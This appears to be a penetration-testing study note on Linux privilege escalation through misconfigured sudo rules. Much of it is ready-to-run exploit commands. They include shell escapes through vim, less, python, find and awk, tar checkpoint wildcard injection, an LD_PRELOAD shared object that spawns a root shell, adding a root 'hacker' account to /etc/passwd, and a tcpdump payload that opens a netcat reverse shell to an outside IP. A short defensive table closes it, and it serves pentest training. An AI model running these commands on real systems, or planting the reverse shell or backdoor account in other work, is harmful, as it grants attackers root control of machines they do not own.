# Sudo Rights Abuse — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** `sudo -l` reveals commands the current user can execute as root, especially with `NOPASSWD` or weak restrictions.
>
> **FLOW:** ENUMERATE → IDENTIFY ALLOWED COMMANDS → MATCH GTFOBINS/VECTOR → EXPLOIT → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `sudo -l` → `/etc/sudoers` → `/etc/sudoers.d/` → GTFOBins lookup
>
> **GOAL:** Execute arbitrary commands or spawn a shell with `root` (or another privileged user) context.

---

## 🎯 OBJECTIVE

Exploit misconfigured `sudo` privileges to bypass authentication and execute commands as a higher-privileged user. A single poorly configured `sudo` entry (e.g., text editors, interpreters, or tools with wildcard/shell escape capabilities) can provide immediate root access.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Enumerate current user's sudo privileges
sudo -l

# Enumerate specific user's sudo privileges (if you have read access to sudoers)
sudo -l -U username
```

## Manual

### Sudo Configuration Analysis

```bash
# Main sudoers file (requires read access)
cat /etc/sudoers | grep -v "^#" | grep -v "^$"

# Additional sudoers configurations
ls -la /etc/sudoers.d/
cat /etc/sudoers.d/* 2>/dev/null
```

### Environment Variable Checks

```bash
# Check for dangerous env_keep settings in sudo -l output
sudo -l | grep -i "env_keep"

# Common dangerous variables: LD_PRELOAD, LD_LIBRARY_PATH, PYTHONPATH
```

> [!CHECK]  
> **Red Flags in `sudo -l` output:**
> 
> - `NOPASSWD:` — No authentication required (highest risk).
> - `(ALL) ALL` — Full unrestricted root access.
> - `*` (Wildcards) — Allows argument injection.
> - **Text editors** (`vim`, `nano`, `vi`) — Direct shell escape.
> - **Interpreters** (`python`, `perl`, `ruby`) — Arbitrary code execution.
> - **Pagers** (`less`, `more`, `man`) — Shell escape via `!`.
> - **System tools** (`find`, `awk`, `tar`, `tcpdump`) — Execution or file manipulation.

---

# 🧭 02 — DECISION TREE

```text
                     sudo -l EXECUTED
                          │
                          ▼
                 Is it (ALL) ALL or (root) ALL?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              sudo su / bash   Check for NOPASSWD
                    │           │
                   ROOT         │
                                ▼
                       What is the allowed command?
                                │
        ┌───────────────┬───────┼───────┬───────────────┐
        ▼               ▼       ▼       ▼               ▼
    Editor          Interpreter  Pager  System Tool   File Op / Wildcard
   (vim, nano)      (python)   (less)  (find, awk)   (tar, cp, systemctl)
        │               │       │       │               │
        ▼               ▼       ▼       ▼               ▼
    Shell escape    os.system   !bash  -exec / !bash  Checkpoint / Overwrite
        │               │       │       │               │
        └───────────────┴───────┴───────┴───────────────┘
                                │
                                ▼
                              ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Text Editors & Pagers

> [!WHEN]  
> You have `sudo` rights to an editor (`vim`, `nano`, `vi`) or pager (`less`, `more`, `man`).

### CHECK

```bash
sudo -l | grep -E "vim|nano|less|more"
```

### EXPLOIT — Vim / Vi

```bash
sudo vim -c ':!/bin/bash'
# OR inside vim: :!/bin/bash
```

### EXPLOIT — Nano

```bash
sudo nano
# Press Ctrl+R (Read File)
# Press Ctrl+X (Execute Command)
# Type: reset; bash 1>&0 2>&0
```

### EXPLOIT — Less / More

```bash
sudo less /etc/passwd
# Type: !/bin/bash
```

### VERIFY

```bash
id
whoami
```

> [!SUCCESS]  
> Expected elevated context: `uid=0(root) gid=0(root)`

---

## Attack Vector 2 — Interpreters

> [!WHEN]  
> You have `sudo` rights to a scripting language interpreter (`python`, `python3`, `perl`, `ruby`).

### CHECK

```bash
sudo -l | grep -E "python|perl|ruby"
```

### EXPLOIT — Python

```bash
sudo python3 -c "import os; os.system('/bin/bash')"
# OR
sudo python3 -c "import pty; pty.spawn('/bin/bash')"
```

### EXPLOIT — Perl

```bash
sudo perl -e 'exec "/bin/bash";'
```

### VERIFY

```bash
id
```

> [!SUCCESS]  
> Expected elevated context: `uid=0(root) gid=0(root)`

---

## Attack Vector 3 — System Utilities (`find`, `awk`)

> [!WHEN]  
> You have `sudo` rights to utilities that support command execution flags.

### CHECK

```bash
sudo -l | grep -E "find|awk"
```

### EXPLOIT — Find

```bash
# Create a dummy file if needed, then execute
sudo find . -exec /bin/bash \; -quit
```

### EXPLOIT — Awk

```bash
sudo awk 'BEGIN {system("/bin/bash")}'
```

---

## Attack Vector 4 — Wildcard Abuse (`tar`)

> [!WHEN]  
> `sudo` allows a command with a wildcard (`*`), such as `tar`, allowing argument injection.

### CHECK

```bash
sudo -l | grep "\*"
# Example: (root) NOPASSWD: /bin/tar -czf /backup/*.tar.gz *
```

### EXPLOIT — Tar Checkpoint Injection

```bash
# 1. Navigate to a directory you control
cd /tmp

# 2. Create the malicious payload script
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh

# 3. Create the checkpoint trigger files
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'

# 4. Trigger the sudo tar command (adjust path to match sudo -l)
sudo tar -czf /backup/archive.tar.gz *
```

### VERIFY

```bash
ls -la /tmp/rootbash
/tmp/rootbash -p
```

---

## Attack Vector 5 — Advanced / Specific Vectors

> [!WHEN]  
> You have `sudo` rights to specific system tools like `tcpdump`, `systemctl`, or file operations (`cp`, `mv`).

### EXPLOIT — tcpdump Post-Rotate

```bash
# 1. Create payload script
cat > /tmp/.test << 'EOF'
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 172.16.5.200 443 > /tmp/f
EOF
chmod +x /tmp/.test

# 2. Execute with tcpdump (triggers payload after 1 second / 1 packet)
sudo tcpdump -ln -i eth0 -w /dev/null -W 1 -G 1 -z /tmp/.test -Z root
```

### EXPLOIT — File Manipulation (`cp` / `mv`)

```bash
# If sudo allows: /bin/cp
sudo cp /bin/bash /tmp/rootbash
sudo chmod +s /tmp/rootbash
/tmp/rootbash -p

# If sudo allows overwriting /etc/passwd or /etc/sudoers
sudo cp /etc/passwd /etc/passwd.bak
echo "hacker:$(openssl passwd -1 password):0:0:root:/root:/bin/bash" | sudo tee -a /etc/passwd
su hacker
```

### EXPLOIT — systemctl Path Traversal

```bash
# If sudo allows: /usr/bin/systemctl restart *
sudo systemctl restart ../../bin/bash
```

---

## Attack Vector 6 — `env_keep` / `LD_PRELOAD` Abuse

> [!WHEN]  
> `sudo -l` shows `env_keep+=LD_PRELOAD` or `env_keep+=LD_LIBRARY_PATH`.

### EXPLOIT — LD_PRELOAD

```c
// 1. Create preload.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
```

```bash
# 2. Compile as shared object
gcc -fPIC -shared -o /tmp/preload.so preload.c -nostartfiles

# 3. Execute with sudo
sudo LD_PRELOAD=/tmp/preload.so <allowed_sudo_command>
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
whoami /groups
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Restore modified files, remove backdoors, and clean up temporary scripts where the engagement requires cleanup.

### Restore `/etc/passwd` or `/etc/sudoers`

```bash
# If you appended to /etc/passwd
sudo sed -i '/^hacker:/d' /etc/passwd

# If you modified /etc/sudoers
sudo visudo # Remove malicious line
```

### Remove SUID Binaries

```bash
sudo rm /tmp/rootbash
sudo rm /tmp/preload.so
sudo rm /tmp/.test
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SUDO ABUSE
│
├── (ALL) ALL?
│      └── YES → sudo su → ROOT
│
├── NOPASSWD Editor (vim/nano)?
│      └── YES → Shell escape (:!/bin/bash)
│
├── NOPASSWD Interpreter (python/perl)?
│      └── YES → os.system('/bin/bash')
│
├── NOPASSWD Pager (less/more)?
│      └── YES → !/bin/bash
│
├── NOPASSWD System Tool (find/awk)?
│      └── YES → -exec /bin/bash or BEGIN {system()}
│
├── Wildcard (*) in command?
│      └── YES → Argument injection (tar checkpoint)
│
└── env_keep LD_PRELOAD?
       └── YES → Compile shared object → sudo LD_PRELOAD=...
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check privileges|`sudo -l`|
|Vim escape|`sudo vim -c ':!/bin/bash'`|
|Nano escape|`Ctrl+R` → `Ctrl+X` → `reset; bash 1>&0 2>&0`|
|Less/More escape|`sudo less /etc/passwd` → `!/bin/bash`|
|Python exec|`sudo python3 -c "import os; os.system('/bin/bash')"`|
|Find exec|`sudo find . -exec /bin/bash \; -quit`|
|Awk exec|`sudo awk 'BEGIN {system("/bin/bash")}'`|
|Tar wildcard|`touch -- '--checkpoint=1'` + `touch -- '--checkpoint-action=exec=sh shell.sh'`|
|Check GTFOBins|`searchsploit <command>` or `gtfobins.github.io`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|NOPASSWD Editors|Audit logs for editor execution as root|Remove editor access; use `visudo` strictly|
|Interpreter Abuse|Process execution monitoring (e.g., `python` as root)|Restrict interpreter access in `sudoers`|
|Wildcard Injection|Unusual argument patterns in audit logs|Avoid wildcards in `sudoers`; use absolute paths|
|LD_PRELOAD Abuse|Audit `LD_PRELOAD` usage in `sudo` commands|Remove `LD_PRELOAD` from `env_keep`|
|SUID Creation|File integrity monitoring on `/tmp` or `/bin`|Restrict `cp`/`mv` to specific, safe destinations|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "sudo is installed."**
> 
> The vulnerability is **excessive control granted to a specific binary that can be subverted to execute arbitrary code or manipulate critical system files.**

> [!TLDR]  
> **1. Run `sudo -l` → 2. Identify NOPASSWD or weak commands → 3. Cross-reference with GTFOBins → 4. Execute escape/injection → 5. Verify root → 6. Clean up.**

> [!WARNING]  
> **Always check GTFOBins:** If a binary is in `sudo -l`, it is highly likely to have a documented privilege escalation method at [gtfobins.github.io](https://gtfobins.github.io/). Search by the exact binary name.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

> [!NOTE] 🔗 Related
> [[🆔 02_SUID]]
